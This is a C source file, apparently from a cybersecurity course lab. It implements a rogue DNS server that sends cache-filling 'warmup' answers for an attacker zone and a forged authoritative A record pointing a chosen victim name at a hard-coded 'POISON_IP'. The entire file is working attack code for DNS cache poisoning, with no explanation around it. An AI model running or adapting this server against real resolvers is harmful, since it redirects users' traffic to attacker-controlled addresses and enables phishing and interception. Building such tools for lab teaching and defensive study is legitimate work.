#include <arpa/inet.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/socket.h>
#include <unistd.h>
#include <stdio.h>

#define DNS_PORT 53
#define MAX_PACKET 2048
#define RR_COUNT 24
#define RR_TTL 60
#define POISON_IP 0xC0A80142U

static int parse_question(const unsigned char *buf, size_t len,
                          char *name, size_t capacity, size_t *end) {
    size_t p = 12, out = 0;
    if (len < 17 || capacity == 0) return -1;
    while (p < len) {
        unsigned int n = buf[p++];
        if (n == 0) {
            if (p + 4 > len) return -1;
            name[out] = '\0';
            *end = p + 4;
            return 0;
        }
        if (n > 63 || n > len - p || out + n + (out != 0 ? 1U : 0U) >= capacity)
            return -1;
        if (out) name[out++] = '.';
        memcpy(name + out, buf + p, n);
        out += n;
        p += n;
    }
    return -1;
}

static int suffix_match(const char *name, const char *suffix) {
    size_t n = strlen(name), s = strlen(suffix);
    if (n < s) return 0;
    if (strcasecmp(name + n - s, suffix) != 0) return 0;
    if (n == s) return 1;
    return name[n - s - 1] == '.';
}

int main(void) {
    const char *target_zone = getenv("TARGET_ZONE");
    const char *target_label = getenv("TARGET_LABEL");
    if (!target_zone || !target_label) return 1;

    char victim_name[512];
    int n = snprintf(victim_name, sizeof(victim_name),
                     "%s.%s.cybercourse.example.com",
                     target_label, target_zone);
    if (n < 0 || (size_t)n >= sizeof(victim_name)) return 1;

    static const char attacker_zone[] = "attacker.cybercourse.example.com";

    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return 1;
    struct sockaddr_in bind_addr;
    memset(&bind_addr, 0, sizeof(bind_addr));
    bind_addr.sin_family = AF_INET;
    bind_addr.sin_port = htons(DNS_PORT);
    bind_addr.sin_addr.s_addr = htonl(INADDR_ANY);
    if (bind(fd, (struct sockaddr *)&bind_addr, sizeof(bind_addr)) != 0) {
        close(fd);
        return 1;
    }

    for (;;) {
        unsigned char buf[MAX_PACKET];
        struct sockaddr_in peer;
        socklen_t peer_len = sizeof(peer);
        ssize_t got = recvfrom(fd, buf, sizeof(buf), 0,
                               (struct sockaddr *)&peer, &peer_len);
        if (got < 0) continue;
        size_t len = (size_t)got, question_end = 0;
        char name[256];
        if (parse_question(buf, len, name, sizeof(name), &question_end) != 0)
            continue;

        if ((buf[2] & 0x80U) != 0 || buf[4] != 0 || buf[5] != 1) continue;
        uint16_t qtype = (uint16_t)(((uint16_t)buf[question_end - 4] << 8) | buf[question_end - 3]);
        uint16_t qclass = (uint16_t)(((uint16_t)buf[question_end - 2] << 8) | buf[question_end - 1]);
        if (qtype != 1 || qclass != 1) continue;

        int is_warmup = suffix_match(name, attacker_zone);
        int is_target = (strcasecmp(name, victim_name) == 0);

        buf[2] = (unsigned char)(0x84U | (buf[2] & 0x01U));
        buf[4] = 0;
        buf[5] = 1;
        buf[6] = 0;

        if (is_warmup) {
            size_t need = question_end + (size_t)RR_COUNT * 16U;
            if (need > sizeof(buf)) continue;
            buf[3] = 0;
            buf[7] = (unsigned char)RR_COUNT;
            memset(buf + 8, 0, 4);
            size_t off = question_end;
            for (int i = 0; i < RR_COUNT; i++) {
                const unsigned char fixed[12] = {
                    0xc0, 0x0c, 0x00, 0x01, 0x00, 0x01,
                    (unsigned char)((RR_TTL >> 24) & 0xff),
                    (unsigned char)((RR_TTL >> 16) & 0xff),
                    (unsigned char)((RR_TTL >> 8) & 0xff),
                    (unsigned char)(RR_TTL & 0xff),
                    0x00, 0x04
                };
                memcpy(buf + off, fixed, sizeof(fixed));
                off += sizeof(fixed);
                buf[off++] = 10;
                buf[off++] = 0;
                buf[off++] = (unsigned char)((i >> 8) & 0xff);
                buf[off++] = (unsigned char)(i & 0xff);
            }
            (void)sendto(fd, buf, off, 0,
                         (struct sockaddr *)&peer, peer_len);
        } else if (is_target) {
            size_t need = question_end + 16U;
            if (need > sizeof(buf)) continue;
            buf[3] = 0;
            buf[7] = 1;
            memset(buf + 8, 0, 4);
            size_t off = question_end;
            const unsigned char answer[12] = {
                0xc0, 0x0c, 0x00, 0x01, 0x00, 0x01,
                (unsigned char)((RR_TTL >> 24) & 0xff),
                (unsigned char)((RR_TTL >> 16) & 0xff),
                (unsigned char)((RR_TTL >> 8) & 0xff),
                (unsigned char)(RR_TTL & 0xff),
                0x00, 0x04
            };
            memcpy(buf + off, answer, sizeof(answer));
            off += sizeof(answer);
            buf[off++] = (unsigned char)((POISON_IP >> 24) & 0xff);
            buf[off++] = (unsigned char)((POISON_IP >> 16) & 0xff);
            buf[off++] = (unsigned char)((POISON_IP >> 8) & 0xff);
            buf[off++] = (unsigned char)(POISON_IP & 0xff);
            (void)sendto(fd, buf, off, 0,
                         (struct sockaddr *)&peer, peer_len);
        } else {
            buf[3] = 3;
            buf[7] = 0;
            memset(buf + 8, 0, 4);
            (void)sendto(fd, buf, question_end, 0,
                         (struct sockaddr *)&peer, peer_len);
        }
    }

    close(fd);
    return 0;
}
